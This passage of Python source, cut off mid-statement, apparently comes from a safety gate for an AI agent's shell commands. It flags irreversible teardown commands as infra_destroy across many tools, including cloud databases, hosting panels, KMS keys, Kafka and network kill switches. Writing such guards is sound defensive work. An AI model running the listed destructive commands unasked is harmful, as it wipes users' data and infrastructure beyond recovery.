    # local profile only, project list/inspect reads,
    # exoframe deploy/list/logs, elestio reads, deploy,
    # reboot, remove-member, volume detach/delete, and
    # cicd pipeline-delete.
    if cmd in ("easypanel", "ep") and sub[:2] == [
            "projects", "destroy"]:
        hits.append("infra_destroy")
    if cmd == "exoframe" and sub[:1] in (["remove"], ["rm"]) \
            and _targets(sub[1:]):
        hits.append("infra_destroy")
    if cmd == "elestio" and (
            sub[:1] == ["delete-service"]
            or sub[:2] in (["projects", "delete"],
                           ["clusters", "delete"])):
        hits.append("infra_destroy")
    # Sandstorm and Appliku teardown: sandstorm
    # uninstall removes the whole self-hosted server
    # under /opt/sandstorm, grains and data included.
    # Appliku apps delete deletes the app with its
    # databases and volume files and cannot be undone
    # (--confirm is a name check an agent can fill in,
    # not a control), clusters delete removes the
    # cluster, and teams delete schedules the whole
    # team estate for permanent removal. Scoped forms
    # stay allowed: sandstorm stop/start, appliku
    # reads, deploy, config unset, the deprecated
    # single-var apps delete-config-var, and datastore,
    # volume, domain, cron, and invite deletes.
    if cmd == "sandstorm" and sub[:1] == ["uninstall"]:
        hits.append("infra_destroy")
    if cmd == "appliku" and sub[:2] in (
            ["apps", "delete"], ["clusters", "delete"],
            ["teams", "delete"]):
        hits.append("infra_destroy")
    # cPanel/WHM and Plesk panel teardown: whmapi1
    # removeacct (and the /scripts/removeacct root form)
    # permanently deletes the hosting account, home
    # files, databases, mail, cron, and DNS zone
    # included (keepdns=1 keeps the zone only). Plesk
    # bin subscription --remove deletes the whole
    # subscription with its sites, files, databases,
    # and mail; site --remove deletes the website, and
    # the legacy domain --remove spelling is the same
    # utility. Scoped forms stay allowed: suspend and
    # unsuspend disable access without deleting data,
    # --remove-subscription only unbinds the service
    # plan, site --off disables, and subdomain removes
    # are scoped.
    if cmd == "whmapi1" and sub[:1] == ["removeacct"]:
        hits.append("infra_destroy")
    if cmd == "removeacct" and sub:
        hits.append("infra_destroy")
    if cmd == "plesk" and sub[:2] in (
            ["bin", "subscription"], ["bin", "site"],
            ["bin", "domain"]) and sub[2:3] in (
            ["--remove"], ["-r"]):
        hits.append("infra_destroy")
    # HestiaCP panel teardown: the v-* wrappers run
    # as root with no confirmation prompt.
    # v-delete-user deletes the user and all their
    # resources (domains, databases, cron, mail,
    # files); v-delete-domain removes web, dns, and
    # mail for the domain; v-delete-web-domain
    # removes the domain folder contents, SSL, and
    # statistics. Scoped forms stay allowed: suspend
    # and unsuspend disable without deleting, and
    # single database, mail, cron, alias, and
    # account-setting deletes are scoped.
    if cmd in ("v-delete-user", "v-delete-domain",
               "v-delete-web-domain"):
        hits.append("infra_destroy")
    # DeployHQ CLI teardown: dhq (binary deployhq)
    # projects delete irreversibly deletes the
    # project, and the raw dhq api escape hatch
    # reaches the same REST delete. Scoped server
    # and server-group deletes only remove a
    # deployment target config, and reads, deploys,
    # and dhq api GET forms stay allowed. Envoyer
    # has no CLI; its deletes gate over HTTP above.
    if cmd in ("dhq", "deployhq") and (
            sub[:2] == ["projects", "delete"]
            or (sub[:1] == ["api"] and len(sub) >= 3
                and sub[1].upper() == "DELETE"
                and [x for x in sub[2].strip("/").split("/")
                     if x][:1] == ["projects"]
                and len([x for x in
                         sub[2].strip("/").split("/")
                         if x]) == 2)):
        hits.append("infra_destroy")
    # CyberPanel and OpenPanel panel teardown:
    # cyberpanel deleteWebsite removes the site
    # files, child domains, databases, mailboxes,
    # and DNS zone with no undo, and deleteUser
    # deletes the user and users they created.
    # OpenPanel opencli user-delete permanently
    # deletes the user and all associated data
    # (the -y form skips the prompt), and
    # domains-delete removes the domain with its
    # mail, DNS, logs, and DKIM keys. Scoped forms
    # stay allowed: suspend and unsuspend disable
    # without deleting, child-domain, database,
    # DNS-zone, package, email, and FTP deletes
    # are scoped, and opencli admin delete only
    # removes an admin-panel account.
    if cmd == "cyberpanel" and sub[:1] in (
            ["deleteUser"], ["deleteWebsite"]):
        hits.append("infra_destroy")
    if cmd == "opencli" and sub[:1] in (
            ["user-delete"], ["domains-delete"]):
        hits.append("infra_destroy")
    # TrueNAS middleware teardown: midclt call
    # pool.dataset.delete runs zfs destroy on the dataset
    # and its data (recursive form takes children too),
    # app.delete removes the installed app, and vm.delete
    # removes the virtual machine. The method is the first
    # dotted token after call, so midclt job/timeout flags
    # before it do not hide it. Query and info calls stay
    # allowed. WSL --unregister permanently deletes the
    # distribution and its whole Linux filesystem; it must
    # be the first argument, so a Linux command run inside
    # a distribution (wsl ls, wsl -d Ubuntu ls) and the
    # terminate/shutdown/export forms stay allowed.
    if cmd == "midclt" and sub[:1] == ["call"]:
        method = next((a for a in sub[1:] if "." in a), "")
        if method in ("pool.dataset.delete", "app.delete",
                      "vm.delete"):
            hits.append("infra_destroy")
    if cmd in ("wsl", "wsl.exe") and args[:1] == ["--unregister"]:
        hits.append("infra_destroy")
    if cmd == "b2" and not dry_run \
            and sub[:2] == ["bucket", "delete"]:
        hits.append("infra_destroy")
    if cmd == "amplify" and (
            sub[:1] == ["delete"]
            or sub[:2] == ["env", "remove"]):
        hits.append("infra_destroy")
    if cmd == "arc" and sub[:1] == ["destroy"]:
        hits.append("infra_destroy")
    if cmd == "wp" and sub[:2] in (
            ["db", "drop"], ["db", "reset"],
            ["site", "empty"]):
        hits.append("infra_destroy")
    # wp plugin/theme delete --all (uninstall is the alias)
    # removes every plugin, or every theme except the active
    # one, from the filesystem in one command. One named
    # plugin or theme, list, and update --all stay allowed.
    if cmd == "wp" and sub[:2] in (
            ["plugin", "delete"], ["plugin", "uninstall"],
            ["theme", "delete"], ["theme", "uninstall"]) \
            and "--all" in sub[2:]:
        hits.append("infra_destroy")
    if cmd == "drush" and sub[:1] in (
            ["sql:drop"], ["sql-drop"]):
        hits.append("infra_destroy")
    # Whole managed data-store deletion: the table, queue,
    # topic, stream, dataset, or database itself through the
    # provider CLI, with no undo on the far side. Read and
    # scoped forms stay allowed: describe/list/show/get, a
    # pubsub subscription delete (one consumer, not the
    # topic), and message-level operations.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["dynamodb", "delete-table"],
            ["elasticache", "delete-replication-group"],
            ["elasticache", "delete-cache-cluster"],
            ["redshift", "delete-cluster"],
            ["sqs", "purge-queue"],
            ["sqs", "delete-queue"],
            ["sns", "delete-topic"],
            ["kinesis", "delete-stream"],
            ["kafka", "delete-cluster"]):
        hits.append("infra_destroy")
    if cmd == "gcloud" and (
            sub[:3] == ["pubsub", "topics", "delete"]
            or sub[:3] == ["firestore", "databases", "delete"]
            or sub[:3] == ["redis", "instances", "delete"]
            or sub[:3] == ["bigtable", "instances", "delete"]
            or sub[:3] == ["spanner", "instances", "delete"]):
        hits.append("infra_destroy")
    if cmd == "bq" and sub[:1] == ["rm"] and _targets(sub[1:]):
        hits.append("infra_destroy")
    if cmd == "az" and (sub[:2] in (
            ["cosmosdb", "delete"], ["redis", "delete"])
            or sub[:3] == ["sql", "server", "delete"]):
        hits.append("infra_destroy")
    if cmd == "turso" and sub[:2] == ["db", "destroy"]:
        hits.append("infra_destroy")
    if cmd == "neonctl" and sub[:2] == ["projects", "delete"]:
        hits.append("infra_destroy")
    if cmd == "pscale" and sub[:2] == ["database", "delete"]:
        hits.append("infra_destroy")
    # PlanetScale leftovers: restore-dump with
    # --overwrite-tables drops each table before restoring
    # over it, the generic api DELETE on the database
    # resource is the same whole-database delete in API
    # form, and branch delete --delete-descendants takes
    # every descendant branch with it. Plain preview-branch
    # delete, api reads, scoped api deletes below the
    # database resource, and restore without the overwrite
    # flag stay allowed.
    if cmd == "pscale" and (
            (sub[:2] == ["database", "restore-dump"]
             and any(a == "--overwrite-tables"
                     or a.startswith("--overwrite-tables=")
                     for a in sub[2:]))
            or (sub[:2] == ["branch", "delete"]
                and "--delete-descendants" in sub[2:])
            or (sub[:2] == ["api", "DELETE"] and len(sub) > 2
                and re.fullmatch(
                    r"/?organizations/[^/]+/databases/[^/]+",
                    sub[2]))):
        hits.append("infra_destroy")
    # Spacelift stack delete removes the stack and its
    # state; --destroy-resources also destroys everything
    # the stack manages. List, show, and cancel stay
    # allowed.
    if cmd == "spacectl" and sub[:2] == ["stack", "delete"]:
        hits.append("infra_destroy")
    # Prefect deployment delete removes the deployment
    # (the top-level --no-prompt form skips confirmation).
    # Listing, inspecting, running, schedule pause/resume,
    # and one scoped flow-run delete stay allowed.
    if cmd == "prefect" and sub[:2] == ["deployment", "delete"]:
        hits.append("infra_destroy")
    # Kestra teardown: deleting a namespace or a flow,
    # bulk-deleting flows or executions (with storage)
    # by query, and the sync forms whose --delete flag
    # removes flows absent from the source (the legacy
    # namespace update does that unless --no-delete).
    # Listing, one scoped execution delete, and a plain
    # executions delete-by-query without storage stay
    # allowed.
    if cmd == "kestractl" and (
            sub[:2] in (["namespaces", "delete"],
                        ["flows", "delete"],
                        ["flows", "delete-by-query"])
            or (sub[:2] == ["executions", "delete-by-query"]
                and "--delete-storage" in sub[2:])
            or (sub[:2] in (["flows", "bulk-update"],
                            ["flows", "namespace-sync"])
                and "--delete" in sub[2:])):
        hits.append("infra_destroy")
    if cmd == "kestra" and (
            sub[:2] == ["flow", "delete"]
            or (sub[:3] == ["flow", "namespace", "update"]
                and "--no-delete" not in sub[3:])):
        hits.append("infra_destroy")
    # Windmill fork-workspace delete removes the whole
    # fork workspace; workspace remove only drops the
    # local CLI profile and stays allowed, as do list
    # and switch.
    if cmd == "wmill" and sub[:2] == ["workspace",
                                      "delete-fork"]:
        hits.append("infra_destroy")
    # n8n account resets delete every non-owner (or
    # every LDAP) user account. Export and deactivate
    # stay allowed.
    if cmd == "n8n" and sub[:1] in (
            ["user-management:reset"], ["ldap:reset"]):
        hits.append("infra_destroy")
    # Dagu teardown: rm --definition deletes the DAG
    # definition, rm --history without --older-than
    # deletes all run history, logs, and artifacts, and
    # cleanup without --retention-days does the same.
    # Retention-scoped trims, dry runs, list, and status
    # stay allowed.
    if cmd == "dagu" and "dry-run" not in longs and (
            (sub[:1] == ["rm"] and (
                "d" in short or "definition" in longs
                or (("H" in short or "history" in longs)
                    and "older-than" not in longs)))
            or (sub[:1] == ["cleanup"]
                and "retention-days" not in longs)):
        hits.append("infra_destroy")
    # Airbyte local uninstall --persisted removes all
    # data and cannot be undone; the bare uninstall
    # keeps the data, and install and status stay
    # allowed.
    if cmd == "abctl" and sub[:2] == ["local", "uninstall"] \
            and "persisted" in longs:
        hits.append("infra_destroy")
    # Fivetran beta delete family: connection, destination,
    # and group deletes tear down the sync pipeline (a group
    # delete takes its connectors and destination config
    # with it), and the transformation, agent, private-link,
    # team, user, webhook, system-key, and log-service
    # deletes are the same whole-resource teardown. List,
    # get, sync, and test stay allowed. The beta track word
    # is stripped in _subcommand_args, so the GA spelling
    # gates the same way.
    if cmd == "fivetran" and (
            (len(sub) >= 2 and sub[1] == "delete" and sub[0] in (
                "connection", "destination", "group",
                "transformation-project", "transformation",
                "connector-sdk-package",
                "hybrid-deployment-agent", "proxy-agent",
                "private-link", "team", "user", "webhook",
                "system-key"))
            or sub[:3] in (["log-service", "account", "delete"],
                           ["log-service", "group", "delete"])):
        hits.append("infra_destroy")
    # Meltano state clear wipes the incremental replication
    # state for a job, so the next run full-refreshes over
    # the destination. State reads and copies, plugin and
    # job config removal from meltano.yml, and a plain
    # --full-refresh run stay allowed.
    if cmd == "meltano" and sub[:2] == ["state", "clear"]:
        hits.append("infra_destroy")
    # dbt Cloud teardown through dbt-cloud: project and
    # environment delete remove the project (an environment
    # delete takes its jobs with it), and job delete and
    # delete-all remove the job definitions. List, get, and
    # job run stay allowed, as does plain dbt run/clean.
    if cmd == "dbt-cloud" and sub[:2] in (
            ["project", "delete"], ["environment", "delete"],
            ["job", "delete"], ["job", "delete-all"]):
        hits.append("infra_destroy")
    # RudderStack teardown: rudder-cli destroy permanently
    # removes every CLI-managed resource in the workspace.
    # Apply is the normal deploy path (terraform apply
    # precedent) and stays allowed, as do validate,
    # workspace reads, and a destroy dry run.
    if cmd == "rudder-cli" and sub[:1] == ["destroy"] \
            and "dry-run" not in longs:
        hits.append("infra_destroy")
    # Estuary teardown: flowctl catalog delete removes a
    # live capture, collection, or materialization spec
    # from the catalog and cannot be undone. Catalog
    # list, pull-specs, test, and publish, and reading a
    # collection, stay allowed.
    if cmd == "flowctl" and sub[:2] == ["catalog", "delete"]:
        hits.append("infra_destroy")
    # The same whole-database / whole-topic teardown on the
    # managed platforms whose CLIs were missed: MongoDB Atlas
    # cluster and project delete (the atlas binary is shared
    # with the migration tool above; clusters/projects are
    # the Atlas forms), Confluent topic, Kafka/ksqlDB/Schema
    # Registry cluster, Flink compute-pool, and environment
    # delete (kafka-topics --delete and rpk topic
    # delete were already gated), and helmfile destroy or
    # delete, which uninstalls every release in the state
    # file (helm uninstall was already gated). Skaffold
    # delete removes every deployed resource the same way.
    # Reads, pause, sync, diff, run, and dev stay allowed, as
    # does a skaffold delete dry run.
    if cmd in ("atlas", "mongodb-atlas") and sub[:2] in (
            ["clusters", "delete"], ["cluster", "delete"],
            ["projects", "delete"]):
        hits.append("infra_destroy")
    # Whole-repository delete through Gitea's tea CLI, like
    # the gh/glab repo delete forms already gated. Listing
    # repos and deleting one release stay allowed.
    if cmd == "tea" and sub[:2] == ["repos", "delete"]:
        hits.append("infra_destroy")
    if cmd == "confluent" and (
            sub[:3] in (["kafka", "topic", "delete"],
                        ["kafka", "cluster", "delete"],
                        ["ksql", "cluster", "delete"],
                        ["schema-registry", "cluster", "delete"],
                        ["flink", "compute-pool", "delete"])
            or sub[:2] == ["environment", "delete"]):
        hits.append("infra_destroy")
    # Whole-project teardown on the Platform.sh/Upsun and
    # Pantheon CLIs: project:delete irreversibly deletes the
    # project with all its data including backups, and
    # organization:delete takes the org with it; terminus
    # site:delete permanently deletes the Pantheon site.
    # Branch-environment deactivation (environment:delete,
    # multidev:delete) is the preview-branch precedent and
    # stays allowed, as do list reads and scoped domain and
    # variable deletes. The generic platform binary name is
    # gated only on these distinctive colon verbs.
    if cmd in ("platform", "upsun") and sub[:1] in (
            ["project:delete"], ["organization:delete"]):
        hits.append("infra_destroy")
    if cmd == "terminus" and sub[:1] == ["site:delete"]:
        hits.append("infra_destroy")
    # SpinupWP and CloudPanel CLI teardown: spinupwp
    # sites:delete and servers:delete mirror the gated
    # HTTP forms, and clpctl site:delete deletes the
    # whole CloudPanel site (--force also removes the
    # confirmation prompt). Cache purge, restarts, and
    # list reads stay allowed, as do clpctl user:delete
    # (panel login only, sites survive),
    # vhost-template:delete, and site:add.
    if cmd == "spinupwp" and sub[:1] in (
            ["sites:delete"], ["servers:delete"]):
        hits.append("infra_destroy")
    if cmd == "clpctl" and sub[:1] == ["site:delete"]:
        hits.append("infra_destroy")
    # Acquia CLI organization delete, the CLI mirror of
    # the gated HTTP form. env:delete removes only a CD
    # environment (preview precedent) and stays allowed.
    if cmd == "acli" and sub[:1] == [
            "api:organizations:delete"]:
        hits.append("infra_destroy")
    # MuleSoft Anypoint CLI teardown, both spellings:
    # v4 colon forms delete a CloudHub, classic, or
    # standalone application or an Exchange asset, and
    # v3 space forms also delete an environment, a VPC,
    # or an API Manager API, none with a confirmation
    # prompt. Stop, start, list, and describe reads and
    # scoped asset page deletes stay allowed.
    if cmd in ("anypoint-cli-v4", "anypoint-cli") and (
            sub[:1] in (["runtime-mgr:application:delete"],
                        ["runtime-mgr:cloudhub-application:"
                         "delete"],
                        ["runtime-mgr:standalone-application:"
                         "delete"],
                        ["exchange:asset:delete"])
            or sub[:3] in (
                ["runtime-mgr", "application", "delete"],
                ["runtime-mgr", "cloudhub-application",
                 "delete"],
                ["account", "environment", "delete"],
                ["cloudhub", "vpc", "delete"],
                ["api-mgr", "api", "delete"],
                ["exchange", "asset", "delete"])):
        hits.append("infra_destroy")
    # Kong Konnect declarative teardown: kongctl delete
    # with a config file or a saved plan deletes every
    # Konnect resource in it. The --dry-run form, scoped
    # token and mesh-resource deletes, and reads stay
    # allowed.
    if cmd == "kongctl" and sub[:1] == ["delete"] \
            and (len(sub) == 1 or sub[1].startswith("-")) \
            and "--dry-run" not in args \
            and any(a in ("-f", "--filename", "--plan")
                    or a.startswith(("--filename=", "--plan="))
                    for a in args):
        hits.append("infra_destroy")
    # ClickHouse Cloud service teardown through
    # clickhousectl (alias chctl): the ClickHouse,
    # managed Postgres, or older generic service delete
    # removes the whole cloud service and its data.
    # List reads, stop, the deletion-protection update
    # (an enabling step, not the delete), and scoped
    # key or ClickPipe deletes stay allowed.
    if cmd in ("clickhousectl", "chctl") and sub[:3] in (
            ["cloud", "clickhouse", "delete"],
            ["cloud", "ch", "delete"],
            ["cloud", "postgres", "delete"],
            ["cloud", "service", "delete"]):
        hits.append("infra_destroy")
    # Tinybird workspace teardown: workspace delete
    # removes the workspace with every data source,
    # pipe, and endpoint, unrecoverable; the deprecated
    # workspace clear alias drops every resource in the
    # cloud workspace the same way. Plain local clear,
    # branch clear/rm (preview-branch precedent),
    # workspace list/current, and members rm stay
    # allowed.
    if cmd == "tb" and (
            sub[:2] == ["workspace", "delete"]
            or (sub[:2] == ["workspace", "clear"]
                and "--cloud" in sub[2:])):
        hits.append("infra_destroy")
    # Xata whole-project and whole-organization
    # teardown: project delete removes the project and
    # its associated resources, organization delete is
    # the immediate destructive variant. Branch delete
    # is the preview-branch precedent and stays allowed,
    # as do list reads and scoped invitation deletes.
    if cmd == "xata" and sub[:2] in (
            ["project", "delete"],
            ["organization", "delete"]):
        hits.append("infra_destroy")
    # Fauna database teardown: database delete (alias
    # db) makes the data inaccessible and recursively
    # deletes scoped keys and child databases; the
    # legacy delete-database form is still in the wild.
    # List and create reads and scoped key deletes stay
    # allowed.
    if cmd == "fauna" and (
            sub[:2] in (["database", "delete"],
                        ["db", "delete"])
            or sub[:1] == ["delete-database"]):
        hits.append("infra_destroy")
    # Clever Cloud application and add-on teardown:
    # clever delete removes the application itself and
    # addon delete deprovisions its database or storage
    # add-on. List reads, restart, and scoped env-var
    # deletes stay allowed. Koyeb apps/services delete
    # is gated with the other PaaS deletes above.
    if cmd == "clever" and (
            sub[:1] == ["delete"]
            or sub[:2] == ["addon", "delete"]):
        hits.append("infra_destroy")
    # Scalingo application teardown: destroy (alias d)
    # irreversibly deletes the app, with the global
    # --app/-a flag able to precede the verb, and
    # addons-remove deprovisions a database or cache
    # add-on. App list, ps, addons list, and logs
    # stay allowed.
    if cmd == "scalingo" and sub[:1] in (
            ["destroy"], ["d"], ["addons-remove"]):
        hits.append("infra_destroy")
    if cmd == "helmfile" and sub[:1] in (
            ["destroy"], ["delete"]) and not dry_run:
        hits.append("infra_destroy")
    if cmd == "skaffold" and sub[:1] == ["delete"] \
            and not dry_run:
        hits.append("infra_destroy")
    # The dev-environment tools tear down the same way
    # skaffold delete does, with the whole-store form behind
    # a flag: tilt down keeps namespaces and volumes unless
    # --delete-namespaces/--delete-volumes, devspace purge
    # removes every deployment unless --deployments names
    # them, and okteto destroy is one named environment
    # until --all (every environment in the namespace),
    # --volumes/-v (the persistent volumes plain destroy
    # keeps), or --dependencies (the dependency repos too).
    # kapp delete removes every resource of the named app,
    # the helm uninstall form already gated. Plain tilt
    # down, a named devspace purge, plain okteto destroy,
    # and kapp inspect/list/deploy stay allowed.
    if cmd == "tilt" and sub[:1] == ["down"] and any(
            a in ("--delete-namespaces", "--delete-volumes")
            or a.startswith(("--delete-namespaces=",
                             "--delete-volumes="))
            for a in sub[1:]):
        hits.append("infra_destroy")
    if cmd == "devspace" and sub[:1] == ["purge"] \
            and not any(a == "--deployments"
                        or a.startswith("--deployments=")
                        for a in sub[1:]):
        hits.append("infra_destroy")
    if cmd == "okteto" and (
            (sub[:1] == ["destroy"] and any(
                a in ("--all", "--volumes", "-v",
                      "--dependencies")
                or a.startswith(("--all=", "--volumes=",
                                 "--dependencies="))
                for a in sub[1:]))
            or (sub[:2] == ["pipeline", "destroy"] and any(
                a in ("--volumes", "-v", "--dependencies")
                or a.startswith(("--volumes=",
                                 "--dependencies="))
                for a in sub[2:]))):
        hits.append("infra_destroy")
    # Okteto namespace delete removes the whole
    # namespace and everything in it, the kubectl
    # delete namespace form already gated. Namespace
    # list and plain okteto down stay allowed.
    if cmd == "okteto" and sub[:2] == ["namespace", "delete"]:
        hits.append("infra_destroy")
    if cmd == "kapp" and sub[:1] == ["delete"] \
            and not dry_run:
        hits.append("infra_destroy")
    # Garden cleanup namespace (alias ns) cleans up
    # everything deployed in the environment and resets it;
    # cleanup deploy with no names deletes every deployed
    # service in the project, while a named deploy, plain
    # deploy, and cleanup remote-variables stay allowed.
    if cmd == "garden" and sub[:1] == ["cleanup"] and (
            sub[1:2] in (["namespace"], ["ns"])
            or (sub[1:2] == ["deploy"]
                and not _garden_cleanup_names(sub[2:]))):
        hits.append("infra_destroy")
    # Telepresence uninstall --all-agents removes every
    # traffic-agent in the namespace and helm uninstall
    # removes the traffic-manager plus all its agents;
    # uninstalling one named workload, leave, quit, and
    # helm install stay allowed. mirrord operator session
    # kill-all forcefully stops every operator session in
    # the cluster; killing one session by id and operator
    # status stay allowed.
    if cmd == "telepresence" and (
            (sub[:1] == ["uninstall"] and any(
                a == "--all-agents"
                or a.startswith("--all-agents=")
                for a in sub[1:]))
            or sub[:2] == ["helm", "uninstall"]):
        hits.append("infra_destroy")
    if cmd == "mirrord" and sub[:3] == [
            "operator", "session", "kill-all"]:
        hits.append("infra_destroy")
    if cmd in ("kafka-topics", "kafka-topics.sh") \
            and "--delete" in args:
        hits.append("infra_destroy")
    # The rest of the Kafka admin scripts destroy cluster
    # state the same way topic delete does: delete-records
    # truncates partitions to an offset, consumer-groups
    # --delete drops committed offsets, streams reset deletes
    # internal topics and offsets, and acls --delete removes
    # the access rules themselves. Scoped forms stay allowed:
    # list/describe, configs --delete-config (one setting),
    # and a streams reset dry run.
    if cmd in ("kafka-delete-records", "kafka-delete-records.sh") \
            and any(a == "--offset-json-file"
                    or a.startswith("--offset-json-file=")
                    for a in args):
        hits.append("infra_destroy")
    if cmd in ("kafka-consumer-groups",
               "kafka-consumer-groups.sh") \
            and "--delete" in args:
        hits.append("infra_destroy")
    if cmd in ("kafka-streams-application-reset",
               "kafka-streams-application-reset.sh") \
            and "--dry-run" not in args:
        hits.append("infra_destroy")
    if cmd in ("kafka-acls", "kafka-acls.sh") \
            and "--delete" in args:
        hits.append("infra_destroy")
    # Vault raft snapshot restore overwrites the whole
    # cluster state with the snapshot, and remove-peer drops
    # a node from the raft set; both sit next to the kv and
    # policy deletes already gated. Snapshot save and
    # list-peers stay allowed.
    if cmd == "vault" and (
            sub[:4] == ["operator", "raft", "snapshot", "restore"]
            or sub[:3] == ["operator", "raft", "remove-peer"]):
        hits.append("infra_destroy")
    # Swift container delete removes every object in the
    # container and then the container; --all empties the
    # account. Deleting named objects is scoped and stays
    # allowed, as do list, stat, and upload.
    if cmd == "swift" and sub[:1] == ["delete"]:
        rest = [a for a in sub[1:] if not a.startswith("-")]
        if "--all" in args or len(rest) == 1:
            hits.append("infra_destroy")
    if cmd == "openstack" and sub[:2] == ["container", "delete"]:
        hits.append("infra_destroy")
    # Registry version withdrawal is the npm unpublish shape
    # on the other registries: cargo yank and gem yank pull a
    # published version out from under every downstream pin.
    # The reversible and read forms stay allowed: cargo yank
    # --undo restores the version, and a bare --help yanks
    # nothing, so the version flag is required.
    if cmd == "cargo" and sub[:1] == ["yank"] \
            and "--undo" not in args and any(
                a in ("--vers", "--version")
                or a.startswith(("--vers=", "--version="))
                for a in args):
        hits.append("infra_destroy")
    if cmd == "gem" and sub[:1] == ["yank"] and any(
            a in ("-v", "--version")
            or a.startswith("--version=") for a in args):
        hits.append("infra_destroy")
    # Identity and access teardown with no undo: a Nomad
    # namespace delete, a keytool
    # entry delete (the signing key itself), and passwd -d,
    # which leaves the account passwordless. List, read,
    # inspect, status, and key generation stay allowed.
    if cmd == "nomad" and sub[:2] == ["namespace", "delete"]:
        hits.append("infra_destroy")
    if cmd == "keytool" and any(
            a in ("-delete", "-deletecert") for a in args):
        hits.append("infra_destroy")
    if cmd == "passwd" and ("d" in short or "delete" in longs):
        hits.append("infra_destroy")
    # Host network kill switches: link down and networking
    # off cut the host off the network, and firewalld panic
    # mode blocks all traffic. Status, allow rules, link up,
    # and networking on stay allowed.
    if cmd == "ip" and sub[:2] == ["link", "set"] \
            and sub[-1:] == ["down"]:
        hits.append("infra_destroy")
    if cmd == "ifconfig" and "down" in args:
        hits.append("infra_destroy")
    if cmd == "firewall-cmd" and "--panic-on" in args:
        hits.append("infra_destroy")
    if cmd == "nmcli" and sub[:2] == ["networking", "off"]:
        hits.append("infra_destroy")
    if cmd == "rabbitmqctl" and sub[:1] in (
            ["delete_vhost"], ["delete_queue"], ["purge_queue"],
            ["reset"], ["force_reset"]):
        hits.append("infra_destroy")
    # Whole-collection deletion through Solr's own CLI, the
    # same shape as the HTTP collections DELETE already
    # covered. Create/status/restart stay allowed.
    if cmd == "solr" and sub[:1] == ["delete"]:
        hits.append("infra_destroy")
    # Airflow db reset burns down and rebuilds the metadata
    # database, every DAG run and task history with it.
    # Migrate, check, retention clean, and one DAG delete
    # stay allowed.
    if cmd == "airflow" and sub[:2] == ["db", "reset"]:
        hits.append("infra_destroy")
    # Whole-workspace recursive deletes: a Databricks
    # workspace delete/rm with --recursive/-r on a root path
    # (/, /Workspace, /Shared, /Users, /Repos, /Volumes)
    # removes every notebook and folder under it, and fs rm
    # -r on the DBFS root, /Volumes, or /mnt empties the
    # store the same way. A named folder recursive delete,
    # a non-recursive delete (which errors on a non-empty
    # directory), and listing stay allowed. Airflow db clean
    # is timestamp-scoped retention maintenance and stays
    # allowed, with or without --yes.
    if cmd == "databricks" and sub[:2] in (
            ["workspace", "delete"], ["workspace", "rm"],
            ["fs", "rm"]) and any(
            a in ("--recursive", "--recursive=true",
                  "--recursive=True")
            or (a.startswith("-") and not a.startswith("--")
                and "r" in a[1:])
            for a in sub[2:]) and any(
            t.rstrip("/") in (
                "", "/Workspace", "/Shared", "/Users",
                "/Repos", "/Volumes", "dbfs:", "dbfs:/Volumes",
                "dbfs:/mnt")
            for t in _targets(sub[2:])):
        hits.append("infra_destroy")
    # gitlab-runner unregister --all-runners unregisters
    # every attached runner and rewrites the config; the
    # operation cannot be undone. One named runner, list,
    # and verify --delete (only runners already removed
    # from GitLab) stay allowed.
    if cmd == "gitlab-runner" and sub[:1] == ["unregister"] \
            and any(a in ("--all-runners",
                          "--all-runners=true",
                          "--all-runners=True")
                    for a in sub[1:]):
        hits.append("infra_destroy")
    # Whole-queue and bulk-workflow purges: celery purge and
    # control discard_all delete every waiting task (a -Q
    # scope still empties whole queues), rq empty removes
    # every job in the named queues or all of them, and a
    # temporal workflow cancel, terminate, or delete with a
    # visibility query is a batch job over every matching
    # execution, not one workflow. The tctl batch start
    # spelling of the same bulk cancel or terminate counts
    # too. Scoped forms stay allowed: one workflow by id,
    # one revoked celery task, reads, worker starts, and a
    # bulk reset, which replays history instead of ending
    # executions.
    if cmd == "celery" and (sub[:1] == ["purge"]
                            or sub[:2] == ["control",
                                           "discard_all"]):
        hits.append("infra_destroy")
    if cmd == "rq" and sub[:1] == ["empty"]:
        hits.append("infra_destroy")
    if cmd == "temporal" and sub[:2] in (
            ["workflow", "terminate"],
            ["workflow", "cancel"],
            ["workflow", "delete"]) and any(
            a in ("--query", "-q")
            or a.startswith("--query=") for a in sub):
        hits.append("infra_destroy")
    # Temporal namespace teardown deletes the namespace with
    # its task queues and executions, no undo: tcld namespace
    # delete (n and d aliases), the temporal cloud spelling,
    # and self-hosted temporal operator namespace delete.
    # Scoped forms stay allowed: namespace get and list,
    # lifecycle delete-protection, delete-region (one region),
    # and export s3 delete (one sink).
    if cmd == "tcld" and sub[:2] in (
            ["namespace", "delete"], ["namespace", "d"],
            ["n", "delete"], ["n", "d"]):
        hits.append("infra_destroy")
    if cmd == "temporal" and sub[:3] in (
            ["cloud", "namespace", "delete"],
            ["operator", "namespace", "delete"]):
        hits.append("infra_destroy")
    if cmd == "tctl" and sub[:2] == ["batch", "start"] \
            and any(a in ("--batch_type=terminate",
                          "--batch_type=cancel",
                          "--batch-type=terminate",
                          "--batch-type=cancel")
                    or (a in ("--batch_type", "--batch-type")
                        and i + 1 < len(sub)
                        and sub[i + 1] in ("terminate",
                                           "cancel"))
                    for i, a in enumerate(sub)):
        hits.append("infra_destroy")
    # Irreversible key and secret destruction: the key material
    # or secret store itself, where everything encrypted under
    # it or held in it is gone with no undo on the far side.
    # Soft-delete and scoped forms stay allowed: a Secrets
    # Manager delete inside its recovery window, an Azure
    # Key Vault delete before purge, a Vault kv delete (which
    # undeletes), a single item delete that lands in trash, and
    # read forms. Only the no-recovery spelling is gated.
    if cmd == "aws" and not dry_run and (
            sub[:2] in (["kms", "schedule-key-deletion"],
                        ["kms", "delete-imported-key-material"])
            or (sub[:2] == ["secretsmanager", "delete-secret"]
                and "--force-delete-without-recovery" in sub)):
        hits.append("infra_destroy")
    if cmd == "gcloud" and (
            sub[:4] in (["kms", "keys", "versions", "destroy"],
                        ["kms", "keys", "versions", "delete"])
            or sub[:3] == ["secrets", "versions", "destroy"]
            or sub[:2] == ["secrets", "delete"]):
        hits.append("infra_destroy")
    if cmd == "az" and (
            sub[:2] == ["keyvault", "purge"]
            or sub[:3] in (["keyvault", "secret", "purge"],
                           ["keyvault", "key", "purge"],
                           ["keyvault", "certificate", "purge"])):
        hits.append("infra_destroy")
    # Private CA teardown: deleting the certificate
    # authority invalidates the CAs and certificates below
    # it in the hierarchy at once, like scheduling a KMS
    # key for deletion disables crypto use at once, even
    # though a restoration window follows. Scoped forms
    # stay allowed: leaf certificate deletes that fail
    # while in use, pool deletes that only succeed once
    # empty, disable and read forms.
    if cmd == "aws" and not dry_run and sub[:2] == [
